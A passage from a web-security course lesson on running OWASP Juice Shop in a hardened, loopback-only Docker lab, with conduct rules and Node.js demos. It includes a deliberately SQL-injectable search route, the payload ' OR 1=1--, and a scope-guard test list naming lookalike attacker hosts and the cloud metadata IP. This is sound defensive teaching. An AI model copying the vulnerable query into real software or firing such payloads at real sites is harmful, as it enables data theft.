    <tr><td><strong>PortSwigger Academy</strong></td><td>Hosted sandbox (browser)</td><td>No</td><td>Extra guided labs for SQLi, XSS, SSRF, CSRF, JWT, and access control</td></tr>
  </tbody>
</table>

<h3>Running OWASP Juice Shop safely in Docker</h3>
<p><strong>OWASP Juice Shop</strong> is an official flagship open-source project of the OWASP Foundation. It looks and behaves like a modern e-commerce storefront (complete with product search, reviews, user login, shopping basket, checkout, and admin APIs), built with <strong>Node.js, Express, Angular, and SQLite</strong>. Under the hood, its authors intentionally planted dozens of realistic security vulnerabilities spanning most categories of the OWASP Top 10 (tagged using the 2021 edition) — from SQL injection and XSS to broken access control, insecure file uploads, and exposed internal endpoints — along with a built-in gamified <strong>Score Board</strong> and optional guided hints (<em>Hacking Instructor</em>).</p>
<p>Before typing a single <code>docker run</code> command, you must understand one networking distinction that separates a safe local lab from an open invitation on café or dorm Wi-Fi: <strong>loopback binding (<code>127.0.0.1</code>)</strong> versus <strong>wildcard binding (<code>0.0.0.0</code>)</strong>.</p>
<ul>
  <li><strong><code>127.0.0.1</code> (loopback interface):</strong> a virtual network card that exists <em>only inside your own machine</em>. Traffic sent to <code>127.0.0.1</code> never leaves your operating system's network stack and never touches your Wi-Fi or Ethernet card. Picture locking your dorm room door so only you can reach the desk inside.</li>
  <li><strong><code>0.0.0.0</code> (all interfaces / wildcard bind):</strong> tells the OS to accept connections arriving on <em>every</em> network interface — loopback, Wi-Fi LAN, Ethernet, VPN, and public IP if on a VPS. In Docker, writing <code>-p 3000:3000</code> without an IP prefix defaults to <code>0.0.0.0:3000</code> (and often IPv6 <code>:::3000</code> too). Picture throwing your dorm door wide open to the entire hallway.</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-1-phong-thi-nghiem-a1.webp" alt="Split illustration comparing an exposed vulnerable container open to a public network on the left versus an isolated container locked inside a local loopback dome connected only to the developer's own laptop on the right."></p>
<p>Look at the contrast above: on the left, publishing a vulnerable container with <code>-p 3000:3000</code> exposes it to every laptop on the same Wi-Fi (or the entire Internet on a VPS). On the right, binding explicitly to <code>-p 127.0.0.1:3000:3000</code> wraps the container so only your own browser and terminal on the same machine can reach port <code>3000</code>.</p>

<p>Binding to <code>127.0.0.1</code> is Layer 1, not the whole defense. Even on your own laptop, a deliberately vulnerable app should run behind <strong>four isolation layers</strong>:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Network</span><span class="lz-v">Publish ports strictly on <code>127.0.0.1:3000:3000</code> so no other device on Wi-Fi, campus LAN, or the Internet can connect.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · Filesystem</span><span class="lz-v">Mount <strong>zero host folders</strong> and never mount <code>/var/run/docker.sock</code>. Even if an exploit reads files inside the container, your laptop's source code, SSH keys, and <code>.env</code> files stay unreachable.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Least privilege</span><span class="lz-v">Drop all Linux kernel capabilities (<code>--cap-drop=ALL</code>), block privilege escalation (<code>--security-opt=no-new-privileges</code>), and cap memory (<code>--memory=512m</code>) and process count (<code>--pids-limit=256</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Ephemeral state</span><span class="lz-v">Use <code>--rm</code> (or <code>docker compose down -v</code>) so stopping the container wipes all modified SQLite rows and gives you a spotless lab next session.</span></div>
</div>

<h4>Launching OWASP Juice Shop with a hardened command</h4>
<p>If you have Docker Desktop (macOS/Windows) or Docker Engine (Linux) installed, run the command below on your machine. <em>(This command is not executed inside this lesson's offline Node runner; run it directly in your terminal when Docker is running. Need a refresher on containers and images? See the optional <a href="/courses/docker">Docker course</a>.)</em></p>
<pre><code class="language-bash"><span class="tok-comment"># Run on your own machine with Docker installed (never on a public VPS)</span>
docker run --rm &#92;
  --name juice-shop &#92;
  -p 127.0.0.1:3000:3000 &#92;
  --cap-drop=ALL &#92;
  --security-opt=no-new-privileges &#92;
  --memory=512m &#92;
  --pids-limit=256 &#92;
  bkimminich/juice-shop</code></pre>
<p>Here is what every single flag does so you never copy-paste commands blindly:</p>
<ul>
  <li><code>--rm</code>: automatically deletes the container as soon as you stop it (<code>Ctrl+C</code> or <code>docker stop juice-shop</code>), resetting the lab cleanly.</li>
  <li><code>--name juice-shop</code>: gives the container a predictable name so you can inspect or stop it easily.</li>
  <li><code>-p 127.0.0.1:3000:3000</code>: maps container port <code>3000</code> <em>only</em> to loopback address <code>127.0.0.1</code> port <code>3000</code> on your host.</li>
  <li><code>--cap-drop=ALL</code>: strips every default Linux <strong>capability</strong> (fine-grained kernel privileges such as raw packet crafting or changing file ownership) that a Node.js web app does not need.</li>
  <li><code>--security-opt=no-new-privileges</code>: prevents any process inside the container from gaining extra privileges via <code>setuid</code>/<code>setgid</code> binaries.</li>
  <li><code>--memory=512m</code> and <code>--pids-limit=256</code>: cap RAM and maximum process count so an accidental infinite loop or fork bomb during a lab experiment cannot freeze your laptop.</li>
  <li><em>Why is <code>--read-only</code> not added directly to that one-liner?</em> Because OWASP Juice Shop initializes its local SQLite database and temporary files inside the container filesystem at startup. If you want a read-only root filesystem as well, you must pair <code>--read-only</code> with writable <code>--tmpfs</code> mounts for the app's temporary/data directories (or check the official image's writable paths with <code>docker diff juice-shop</code> first).</li>
</ul>

<h4>Reusable <code>docker-compose.yml</code> and verifying your lab is truly private</h4>
<p>Typing all seven flags every study session gets tedious — and tired developers forget <code>127.0.0.1:</code>. Put the hardened configuration into a dedicated folder (for example <code>~/sec-lab/docker-compose.yml</code>) and verify the port binding every time before opening the browser <em>(illustration for your local Docker machine; not executed in the offline Node demo folder)</em>:</p>
<pre><code class="language-yaml"><span class="tok-comment"># ~/sec-lab/docker-compose.yml — run with: docker compose up</span>
services:
  juice-shop:
    image: bkimminich/juice-shop:latest
    container_name: juice-shop-lab
    ports:
      - "127.0.0.1:3000:3000"
    cap_drop:
      - ALL
    security_opt:
      - no-new-privileges:true
    mem_limit: 512m
    pids_limit: 256
    restart: "no"</code></pre>
<p>After running <code>docker compose up</code>, open a second terminal and run two quick checks before touching the browser:</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Confirm the port binding starts with 127.0.0.1: (NOT 0.0.0.0: or :::)</span>
docker ps --format "table {{.Names}}&#92;t{{.Ports}}"
<span class="tok-comment"># Expected column: 127.0.0.1:3000-&gt;3000/tcp</span>

<span class="tok-comment"># 2. Confirm the app responds locally and inspect HTTP headers</span>
curl -i http://127.0.0.1:3000/rest/admin/application-version

<span class="tok-comment"># 3. When finished studying, tear down cleanly</span>
docker compose down -v</code></pre>
<p>Now open <code>http://127.0.0.1:3000</code> in your browser. Your first introductory exploration in OWASP Juice Shop is famously harmless and teaches real web reconnaissance: open Browser DevTools (<code>F12</code> → <strong>Sources</strong> / <strong>Network</strong>), inspect the frontend JavaScript bundle or router paths, and discover the hidden <strong>Score Board</strong> page (<code>http://127.0.0.1:3000/#/score-board</code>). The moment you load it, Juice Shop awards your first solved challenge and lists all remaining challenges grouped by difficulty (1 to 6 stars) and OWASP category, with optional step-by-step hints if you get stuck.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I ran <code>docker run -p 3000:3000 bkimminich/juice-shop</code> on my Linux VPS, but I already enabled <code>ufw deny 3000</code> so nobody outside can reach it!"</strong> Wrong — and this trap catches experienced engineers every week. On Linux, Docker Engine by default inserts packet-forwarding rules directly into the <code>iptables</code> / <code>nftables</code> <code>DOCKER</code> chain, which are evaluated <em>before</em> UFW's standard input rules. That means <code>-p 3000:3000</code> silently punches right through UFW and exposes your deliberately vulnerable app to the entire public Internet. Even on macOS or Windows at a café or university dorm, <code>-p 3000:3000</code> binds <code>0.0.0.0</code>, letting anyone on the same Wi-Fi connect to <code>http://&lt;your-LAN-IP&gt;:3000</code>. Fix: <strong>always write <code>-p 127.0.0.1:3000:3000</code></strong>, never deploy deliberately vulnerable apps onto a public VPS, and verify with <code>docker ps</code>.</p></div>

<h3>Safety rules, ethics, and the attacker's angle</h3>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-1-phong-thi-nghiem-a2.webp" alt="Illustration of a vulnerable practice app safely sealed inside a transparent laboratory fume hood, isolated by shield barriers from the host disk, private keys, and external network."></p>
<p>Every remaining chapter in this course — SQL injection (<a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">1.1</a>), OS command injection (<a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">1.3</a>), SSRF (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">6.1</a>), and security scanners (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">10.2</a>) — refers back to the <strong>Six Non-Negotiable Lab Rules</strong> below. Memorize them now:</p>
<div class="callout warn"><strong>The Six Non-Negotiable Rules of Engagement for this course:</strong>
<ol>
  <li><strong>Loopback or written permission only:</strong> run payloads strictly against your own local lab on <code>127.0.0.1</code> / <code>localhost</code>, an official learning sandbox (PortSwigger Web Security Academy, authorized CTF), or a target where you hold explicit written authorization / a published Bug Bounty scope.</li>
  <li><strong>Never deploy vulnerable apps to a public VPS:</strong> especially never on the same server hosting your personal web app, PostgreSQL database, Redis cache, or Nginx reverse proxy.</li>
  <li><strong>Never mount host secrets or <code>docker.sock</code> into a lab container:</strong> keep the container isolated from <code>/</code>, <code>$HOME</code>, <code>/etc</code>, and <code>/var/run/docker.sock</code>.</li>
  <li><strong>Synthetic data only:</strong> never type your real passwords, real student emails, or live API keys into a vulnerable practice app, and never copy production customer data into a local test lab.</li>
  <li><strong>Verify before testing, destroy after finishing:</strong> confirm <code>127.0.0.1:</code> in <code>docker ps</code> before running tools, and stop/remove the container when your study session ends.</li>
  <li><strong>Stop immediately on real sites:</strong> if you accidentally encounter a strange error or broken access control on a live website during normal use, <strong>stop probing right away</strong>. Do not test "just one more payload" — report it responsibly through the site's official security contact if appropriate.</li>
</ol>
</div>

<h4>Play "what if?" — four real scenarios students face</h4>
<ul>
  <li><strong>What if you run <code>-p 3000:3000</code> in a coffee shop or campus dorm Wi-Fi?</strong> Another user on the same Wi-Fi can scan port <code>3000</code> on the local subnet, open your Juice Shop instance, and exploit built-in SSRF or code-execution challenges to probe services running on your laptop or internal LAN.</li>
  <li><strong>What if you mount <code>-v /var/run/docker.sock:/var/run/docker.sock</code> or <code>-v $HOME:/work</code> into a vulnerable container?</strong> The Docker socket gives full administrative control over the Docker daemon on your host. A single command-injection or path-traversal flaw inside the lab app turns into reading your SSH keys, cloud credentials, or launching a privileged host container (<strong>container escape</strong>).</li>
  <li><strong>What if your team copies a real production SQL dump into a dev/lab environment "to test realistic data"?</strong> Any vulnerable feature, verbose log, or leaked laptop immediately becomes a real personal-data breach. Always generate fake seed data instead.</li>
  <li><strong>What if you try a single quote <code>'</code> or <code>' OR 1=1--</code> on a university portal or a small online shop "just out of curiosity, without stealing anything"?</strong> Unauthorized probing triggers intrusion-detection alerts, can block your IP or campus account, can unintentionally corrupt records or crash a fragile server, and can violate computer-crime laws and university disciplinary rules.</li>
</ul>

<h4>The attacker's angle: what real adversaries do to exposed containers and staging apps</h4>
<p>Why are we so strict about <code>127.0.0.1</code> and container flags? Because automated attackers actively hunt for sloppy lab and container setups around the clock:</p>
<ul>
  <li><strong>Exposed Docker APIs (<code>2375/tcp</code>) and over-privileged containers (Kinsing &amp; TeamTNT campaigns — sources: Aqua Security Team Nautilus and Palo Alto Networks Unit 42 reports, documented from 2020 onward):</strong> Automated threat campaigns scan widely for unauthenticated Docker API endpoints on port <code>2375</code> (as well as exposed vulnerable web containers), then spin up containers to run cryptocurrency miners and steal cloud credentials (or abuse privileged containers and mounted host paths to escape onto the host). <em>Defense:</em> never expose Docker daemon TCP ports without mutual TLS authentication, bind local labs strictly to <code>127.0.0.1</code>, never mount <code>docker.sock</code>, and apply <code>--cap-drop=ALL</code> + <code>--security-opt=no-new-privileges</code>.</li>
  <li><strong>Exposed staging, debug, and test apps (OWASP A02:2025 Security Misconfiguration, formerly A05:2021; CWE-16 / CWE-215):</strong> Many real breaches do not break through a hardened production frontend — they walk straight through a forgotten staging server, leftover <code>/debug</code> route, or default-password sandbox left exposed to the Internet without authentication. <em>Defense:</em> keep test/lab environments off the public Internet (loopback or authenticated VPN only), disable debug endpoints in production, and populate non-production environments strictly with fake data.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I only typed <code>' OR 1=1--</code> into a real website's search box to see if it had a bug — I didn't download any data, so it's harmless!"</strong> From a legal and operational standpoint, <strong>unauthorized testing is still unauthorized</strong>. Many jurisdictions (including Vietnam's cybersecurity and penal provisions on illegal interference with computer networks, as well as the U.S. CFAA and similar laws worldwide) focus on <em>accessing or interfering without authorization</em>, not just whether you profited. Worse, a careless test payload against a live database or admin form can trigger unintended updates, lock accounts, or take down a real service. Keep 100% of your curiosity inside your own <code>127.0.0.1</code> lab or an authorized Bug Bounty / learning sandbox.</p></div>

<h4>How to detect an accidentally exposed lab (and half-fixes to avoid)</h4>
<p>Before running any security tool or leaving a lab container running, verify listening sockets directly on your operating system:</p>
<ul>
  <li><strong>Docker port table (all OS):</strong> <code>docker ps --format "table {{.Names}}&#92;t{{.Ports}}"</code> — verify every entry says <code>127.0.0.1:...</code>.</li>
  <li><strong>macOS:</strong> <code>lsof -iTCP -sTCP:LISTEN -nP | grep 3000</code> — should show <code>127.0.0.1:3000</code>, not <code>*:3000</code>.</li>
  <li><strong>Linux:</strong> <code>ss -tulpn | grep 3000</code> — should show <code>127.0.0.1:3000</code>, not <code>0.0.0.0:3000</code> or <code>[::]:3000</code>.</li>
  <li><strong>Windows (PowerShell/CMD):</strong> <code>netstat -ano | findstr :3000</code> — check the local address column is <code>127.0.0.1:3000</code>.</li>
  <li><strong>Container inspection &amp; company scanners:</strong> <code>docker inspect juice-shop-lab</code> reveals exact <code>HostConfig.PortBindings</code>, <code>Binds</code>, <code>CapDrop</code>, and <code>Privileged</code> settings; in CI pipelines, teams automate these checks with <strong>Trivy</strong>, <strong>Docker Scout</strong>, and <strong>Hadolint</strong> (covered in <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Lesson 7.3</a> and <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>).</li>
</ul>

<table>
  <thead>
    <tr><th>Lab / container mistake</th><th>Half-fix that FEELS safe (NOT enough)</th><th>Correct engineering practice</th></tr>
  </thead>
  <tbody>
    <tr><td>Running Juice Shop with <code>-p 3000:3000</code></td><td>"My VPS has <code>ufw deny 3000</code> enabled"</td><td>Always bind explicitly with <code>-p 127.0.0.1:3000:3000</code> (Docker bypasses UFW on Linux) and run labs on your local machine, not a production VPS</td></tr>
    <tr><td>Hiding a lab on a public server</td><td>"I changed the port to <code>48921</code> so nobody will guess it" (security by obscurity)</td><td>Automated scanners sweep high ports too; keep vulnerable apps strictly on <code>127.0.0.1</code> (or behind an authenticated SSH tunnel on a dedicated isolated throwaway host)</td></tr>
    <tr><td>Running a vulnerable container with default privileges</td><td>"Docker is already a sandbox so I don't need extra flags"</td><td>Add <code>--cap-drop=ALL</code>, <code>--security-opt=no-new-privileges</code>, <code>--memory</code>, <code>--pids-limit</code>, and zero host mounts (no <code>docker.sock</code>, no <code>$HOME</code>)</td></tr>
    <tr><td>Reusing a lab across sessions</td><td>Press <code>Ctrl+C</code> and leave old containers and mutated databases lying around</td><td>Run with <code>--rm</code> or <code>docker compose down -v</code> so every session starts from a known clean state</td></tr>
    <tr><td>Populating a test lab with data</td><td>Copy a real database dump from production or type your real Gmail password</td><td>Use 100% synthetic/fake seed accounts and dummy tokens only</td></tr>
  </tbody>
</table>

<h3>Hands-on step by step: build a local Mini Lab, a Docker config auditor, and a scope guard</h3>
<p>Even before downloading a single Docker image, you can experience the full <strong>break → inspect → patch → test</strong> lab workflow right now in pure Node.js. Remember our <strong>Rule 1</strong>: every script below runs <strong>100% locally on your own machine</strong> using in-memory SQLite and local <code>127.0.0.1</code> request objects — zero external network calls and zero third-party packages.</p>
<p><strong>Runtime requirement:</strong> <strong>Node.js 22.13+</strong> (or Node 23.4+, including Node 26) runs <code>node:sqlite</code> without flags (an <code>ExperimentalWarning</code> on older 22.x/23.x releases is normal; Node 22.5–22.12 requires passing <code>--experimental-sqlite</code>). Like Lessons 0.8 and 0.9, Demo 1 uses built-in Web Standard <code>Request</code>/<code>Response</code> objects directly in process so it runs identically on macOS, Windows, and Linux without ever hitting port conflicts or sandbox firewall errors.</p>
<p><em>Quick syntax note before reading Demo 1:</em> <code>export function createMiniLab({ hardened = false } = {})</code> uses <strong>object destructuring with default values</strong> — calling <code>createMiniLab()</code> with no arguments automatically sets <code>hardened</code> to <code>false</code>, while <code>createMiniLab({ hardened: true })</code> switches on the patched handlers. And <code>encodeURIComponent("' OR 1=1--")</code> safely encodes spaces and quotes into URL query format (<code>%27%20OR%201%3D1--</code>) just like a browser does.</p>

<h4>Step 1 — Build and run your own Mini Vulnerable Shop (and patch it)</h4>
<p>Save this file as <code>chay/sec-0-1-phong-thi-nghiem/01-mini-lab-co-lo.mjs</code> and run <code>node chay/sec-0-1-phong-thi-nghiem/01-mini-lab-co-lo.mjs</code>. Notice how Mode 1 intentionally mirrors two real OWASP Juice Shop patterns — an SQL-injectable <code>/api/search</code> route that reveals a hidden product flag, plus an exposed <code>/api/debug/config</code> route — while Mode 2 fixes both cleanly:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 01-mini-lab-co-lo.mjs — Mini vulnerable shop running 100% locally in Node.js (zero Docker/packages).</span>
<span class="tok-comment">// Uses built-in node:sqlite (Node 22.13+ without flags) and Web Standard Request/Response.</span>
import { DatabaseSync } from 'node:sqlite';
import { pathToFileURL } from 'node:url';

export function createMiniLab({ hardened = false } = {}) {
  const db = new DatabaseSync(':memory:');
  db.exec(&#96;
    CREATE TABLE products (
      id INTEGER PRIMARY KEY,
      name TEXT NOT NULL,
      price INTEGER NOT NULL,
      is_hidden INTEGER NOT NULL DEFAULT 0
    );
    INSERT INTO products (name, price, is_hidden) VALUES
      ('Apple Juice', 25000, 0),
      ('Orange Juice', 28000, 0),
      ('LAB_FLAG{hidden_item_exposed}', 0, 1);
  &#96;);

  async function handle(request) {
    const url = new URL(request.url);

    <span class="tok-comment">// Route 1: product search (vulnerable string concatenation vs. parameterized query)</span>
    if (request.method === 'GET' &amp;&amp; url.pathname === '/api/search') {
      const q = url.searchParams.get('q') ?? '';
      let rows;
      if (!hardened) {
        <span class="tok-comment">// VULNERABLE: untrusted query string concatenated directly into SQL</span>
        const sql =
          "SELECT id, name, price FROM products WHERE is_hidden = 0 AND name LIKE '%" +
          q +
          "%'";
        rows = db.prepare(sql).all();
      } else {
        <span class="tok-comment">// PATCHED: parameterized query keeps SQL structure separate from user data</span>
        const stmt = db.prepare(
          'SELECT id, name, price FROM products WHERE is_hidden = 0 AND name LIKE ?'
        );
        rows = stmt.all('%' + q + '%');
      }
      return Response.json({ count: rows.length, items: rows }, { status: 200 });
    }

    <span class="tok-comment">// Route 2: leftover debug endpoint (Security Misconfiguration — OWASP A02:2025)</span>
    if (request.method === 'GET' &amp;&amp; url.pathname === '/api/debug/config') {
      if (hardened) {
        return Response.json({ error: 'Not Found' }, { status: 404 });
      }
      return Response.json(
        {
          appEnv: 'lab-vulnerable',
          dbEngine: 'sqlite-in-memory',
          scoreBoardHint: '/#/score-board',
          fakeAdminEmail: 'admin@mini-juice.local',
        },
        { status: 200 }
      );
    }

    return Response.json({ error: 'Not Found' }, { status: 404 });
  }

  return { handle, close: () =&gt; db.close() };
}

async function runScenario(label, hardened) {
  console.log('=== ' + label + ' ===');
  const lab = createMiniLab({ hardened });

  const calls = [
    ['Normal search (Apple)', 'http://127.0.0.1:18510/api/search?q=Apple'],
    [
      'SQLi probe on lab',
      'http://127.0.0.1:18510/api/search?q=' + encodeURIComponent("' OR 1=1--"),
    ],
    ['Debug config probe', 'http://127.0.0.1:18510/api/debug/config'],
  ];

  for (const [title, targetUrl] of calls) {
    const res = await lab.handle(new Request(targetUrl, { method: 'GET' }));
    const data = await res.json();
    console.log('[' + title + '] HTTP ' + res.status + ' -&gt; ' + JSON.stringify(data));
  }

  lab.close();
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  await runScenario('MODE 1: DELIBERATELY VULNERABLE LAB (hardened = false)', false);
  console.log('');
  await runScenario('MODE 2: PATCHED APP (hardened = true)', true);
}</code></pre>
<div class="out">=== MODE 1: DELIBERATELY VULNERABLE LAB (hardened = false) ===
[Normal search (Apple)] HTTP 200 -&gt; {"count":1,"items":[{"id":1,"name":"Apple Juice","price":25000}]}
[SQLi probe on lab] HTTP 200 -&gt; {"count":3,"items":[{"id":1,"name":"Apple Juice","price":25000},{"id":2,"name":"Orange Juice","price":28000},{"id":3,"name":"LAB_FLAG{hidden_item_exposed}","price":0}]}
[Debug config probe] HTTP 200 -&gt; {"appEnv":"lab-vulnerable","dbEngine":"sqlite-in-memory","scoreBoardHint":"/#/score-board","fakeAdminEmail":"admin@mini-juice.local"}

=== MODE 2: PATCHED APP (hardened = true) ===
[Normal search (Apple)] HTTP 200 -&gt; {"count":1,"items":[{"id":1,"name":"Apple Juice","price":25000}]}
[SQLi probe on lab] HTTP 200 -&gt; {"count":0,"items":[]}
[Debug config probe] HTTP 404 -&gt; {"error":"Not Found"}</div>
<p>Read those two halves side by side. In Mode 1, searching for <code>' OR 1=1--</code> broke out of <code>LIKE '%...%'</code>, bypassed <code>is_hidden = 0</code>, and dumped <code>LAB_FLAG{hidden_item_exposed}</code> (we dissect SQL injection deeply in <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Lesson 1.1</a>), while <code>/api/debug/config</code> leaked internal configuration. In Mode 2, the exact same probes returned zero rows and <code>HTTP 404</code>, while normal search for <code>Apple</code> stayed intact. <em>(Note: the <code>hardened</code> boolean is purely a teaching switch so one file can demonstrate before/after; in real applications, never ship a vulnerable toggle — always use parameterized queries and omit debug routes altogether.)</em></p>

<h4>Step 2 — Write an automated Docker Lab Safety Auditor</h4>
<p>Instead of hoping you remember all six Docker isolation rules, turn them into code you can run before starting any container. Save <code>chay/sec-0-1-phong-thi-nghiem/02-kiem-cau-hinh-lab.mjs</code> and run it:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 02-kiem-cau-hinh-lab.mjs — Audit a Docker lab configuration before launching a vulnerable app.</span>
import { pathToFileURL } from 'node:url';

const DANGEROUS_HOST_PATHS = ['/var/run/docker.sock', '/etc', '/root', '/home', '/Users'];

export function auditLabContainer(config) {
  const findings = [];

  <span class="tok-comment">// Rule 1: Every published port must be bound explicitly to 127.0.0.1 (hostIP:hostPort:containerPort)</span>
  for (const portSpec of config.ports ?? []) {
    const parts = portSpec.split(':');
    const isLoopback = parts.length === 3 &amp;&amp; parts[0] === '127.0.0.1';
    if (!isLoopback) {
      findings.push({
        level: 'CRITICAL',
        rule: 'LOOPBACK_ONLY',
        detail:
          'Port "' +
          portSpec +
          '" exposes the vulnerable app to LAN/Internet (use "127.0.0.1:' +
          portSpec +
          '").',
      });
    }
  }

  <span class="tok-comment">// Rule 2: Never mount host filesystem roots, home folders, or docker.sock</span>
  for (const vol of config.volumes ?? []) {
    const hostPath = vol.split(':')[0];
    const isDangerous =
      hostPath === '/' ||
      DANGEROUS_HOST_PATHS.some((p) =&gt; hostPath === p || hostPath.startsWith(p + '/'));
    if (isDangerous) {
      findings.push({
        level: 'CRITICAL',
        rule: 'NO_DANGEROUS_MOUNTS',
        detail: 'Mount "' + vol + '" lets a compromised lab touch the host OS or Docker daemon.',
      });
    }
  }

  <span class="tok-comment">// Rule 3: Never run lab containers in privileged mode</span>
  if (config.privileged) {
    findings.push({
      level: 'CRITICAL',
      rule: 'NO_PRIVILEGED',
      detail: 'privileged=true disables core Linux container isolation.',
    });
  }

  <span class="tok-comment">// Rule 4: Drop all Linux capabilities by default</span>
  if (!Array.isArray(config.capDrop) || !config.capDrop.includes('ALL')) {
    findings.push({
      level: 'HIGH',
      rule: 'DROP_CAPABILITIES',
      detail: 'Add --cap-drop=ALL so the app cannot abuse extra Linux kernel capabilities.',
    });
  }

  <span class="tok-comment">// Rule 5: Block setuid / privilege escalation inside the container</span>
  if (!config.noNewPrivileges) {
    findings.push({
      level: 'HIGH',
      rule: 'NO_NEW_PRIVILEGES',
      detail: 'Add --security-opt=no-new-privileges to prevent privilege escalation.',
    });
  }

  <span class="tok-comment">// Rule 6: Cap memory and process count to prevent laptop freeze / fork bombs</span>
  if (!config.memoryLimit || !config.pidsLimit) {
    findings.push({
      level: 'MEDIUM',
      rule: 'RESOURCE_LIMITS',
      detail: 'Set both memoryLimit (e.g. "512m") and pidsLimit (e.g. 256).',
    });
  }

  return {
    safe: findings.length === 0,
    findings,
  };
}

function printReport(name, config) {
  const result = auditLabContainer(config);
  console.log('=== Audit: ' + name + ' ===');
  if (result.safe) {
    console.log('[PASS] All 6 lab isolation checks passed -&gt; SAFE TO RUN LOCALLY');
    return;
  }
  for (const f of result.findings) {
    console.log('[FAIL][' + f.level + '] ' + f.rule + ': ' + f.detail);
  }
  console.log('Verdict: UNSAFE (' + result.findings.length + ' issues found)');
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  const unsafeStudentConfig = {
    image: 'bkimminich/juice-shop',
    ports: ['3000:3000'],
    volumes: ['/var/run/docker.sock:/var/run/docker.sock'],
    privileged: true,
    capDrop: [],
    noNewPrivileges: false,
    memoryLimit: null,
    pidsLimit: null,
  };

  const safeJuiceShopConfig = {
    image: 'bkimminich/juice-shop',
    ports: ['127.0.0.1:3000:3000'],
    volumes: [],
    privileged: false,
    capDrop: ['ALL'],
    noNewPrivileges: true,
    memoryLimit: '512m',
    pidsLimit: 256,
  };

  printReport('UNSAFE student lab config', unsafeStudentConfig);
  console.log('');
  printReport('SAFE hardened Juice Shop config', safeJuiceShopConfig);
}</code></pre>
<div class="out">=== Audit: UNSAFE student lab config ===
[FAIL][CRITICAL] LOOPBACK_ONLY: Port "3000:3000" exposes the vulnerable app to LAN/Internet (use "127.0.0.1:3000:3000").
[FAIL][CRITICAL] NO_DANGEROUS_MOUNTS: Mount "/var/run/docker.sock:/var/run/docker.sock" lets a compromised lab touch the host OS or Docker daemon.
[FAIL][CRITICAL] NO_PRIVILEGED: privileged=true disables core Linux container isolation.
[FAIL][HIGH] DROP_CAPABILITIES: Add --cap-drop=ALL so the app cannot abuse extra Linux kernel capabilities.
[FAIL][HIGH] NO_NEW_PRIVILEGES: Add --security-opt=no-new-privileges to prevent privilege escalation.
[FAIL][MEDIUM] RESOURCE_LIMITS: Set both memoryLimit (e.g. "512m") and pidsLimit (e.g. 256).
Verdict: UNSAFE (6 issues found)

=== Audit: SAFE hardened Juice Shop config ===
[PASS] All 6 lab isolation checks passed -&gt; SAFE TO RUN LOCALLY</div>
<p><em>Why split on <code>:</code> in Rule 1 instead of using <code>startsWith()</code>?</em> Unlike a URL (where prefix checks break easily, as you will see in Step 3's Trap below), a Docker <code>ports</code> entry is a colon-delimited <code>hostIP:hostPort:containerPort</code> spec rather than a URL. Splitting with <code>portSpec.split(':')</code> and checking <code>parts.length === 3 &amp;&amp; parts[0] === '127.0.0.1'</code> isolates the exact bind IP field cleanly without relying on raw prefix matching.</p>

<h4>Step 3 — Build a Scope Guard so your test scripts can never hit an external host</h4>
<p>Whenever you write a Node.js script to send security test requests, put a <strong>Scope Guard</strong> at the front of the client so a typo in an environment variable can never fire payloads at a real domain, a LAN peer, or a cloud metadata IP. Save <code>chay/sec-0-1-phong-thi-nghiem/03-luat-pham-vi-an-toan.mjs</code> and run it:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 03-luat-pham-vi-an-toan.mjs — Enforce a strict local-lab scope guard before sending any test request.</span>
import { pathToFileURL } from 'node:url';

const ALLOWED_LOOPBACK_HOSTS = new Set(['127.0.0.1', 'localhost', '[::1]']);
const ALLOWED_FIXED_PORTS = new Set([3000, 8080]);

function isAllowedLabPort(portNumber) {
  if (ALLOWED_FIXED_PORTS.has(portNumber)) return true;
  return portNumber &gt;= 18500 &amp;&amp; portNumber &lt;= 18599;
}

export function assertInLabScope(rawUrl) {
  let parsed;
  try {
    parsed = new URL(rawUrl);
  } catch {
    return { allowed: false, reason: 'Invalid URL syntax' };
  }

  if (parsed.protocol !== 'http:' &amp;&amp; parsed.protocol !== 'https:') {
    return { allowed: false, reason: 'Protocol not allowed: ' + parsed.protocol };
  }

  if (parsed.username || parsed.password) {
    return { allowed: false, reason: 'Credentials in URL authority are forbidden' };
  }

  const host = parsed.hostname.toLowerCase();
  if (!ALLOWED_LOOPBACK_HOSTS.has(host)) {
    return { allowed: false, reason: 'Non-loopback host blocked: ' + host };
  }

  const port = Number(parsed.port || (parsed.protocol === 'https:' ? 443 : 80));
  if (!isAllowedLabPort(port)) {
    return { allowed: false, reason: 'Port outside approved lab range: ' + port };
  }

  return { allowed: true, reason: 'Approved local lab target (' + host + ':' + port + ')' };
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  <span class="tok-comment">// Show why naive startsWith() fails on lookalike hostnames</span>
  const spoofedUrl = 'http://127.0.0.1.evil.example:3000/api/search';
  console.log('Naive startsWith("http://127.0.0.1") on spoofed URL -&gt; ' + spoofedUrl.startsWith('http://127.0.0.1'));
  console.log('');

  const testTargets = [
    'http://127.0.0.1:3000/#/score-board',
    'http://localhost:18510/api/search?q=Apple',
    'http://127.0.0.1:8080/WebGoat',
    'http://127.0.0.1.evil.example:3000/api/search',
    'http://localhost@evil.example:3000/api/search',
    'http://0.0.0.0:3000/',
    'http://192.168.1.10:3000/',
    'http://169.254.169.254/latest/meta-data/',
  ];

  for (const target of testTargets) {
